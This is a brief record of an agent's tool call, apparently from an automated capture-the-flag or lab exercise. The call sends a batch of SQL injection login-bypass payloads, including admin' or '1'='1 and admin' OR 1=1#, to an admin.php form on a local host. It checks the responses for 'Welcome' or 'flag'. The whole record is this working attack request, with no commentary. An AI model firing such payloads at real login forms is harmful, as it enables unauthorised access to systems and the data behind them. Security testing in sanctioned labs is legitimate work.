# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"Invalid","max-body-size":2048,"max-requests":4,"method":"POST","packet":"POST /admin.php HTTP/1.1\r\nHost: 127.0.0.1:32874\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername={{list::row(admin' or '1'='1|admin' or '1'='1' -- |admin' OR 1=1#|admin\" or \"1\"=\"1)}}\u0026password={{list::row(x|x|x|x)}}","regexp-match":"Invalid|Welcome|Admin|flag"},"identifier":"login_bypass_batch3"}
```

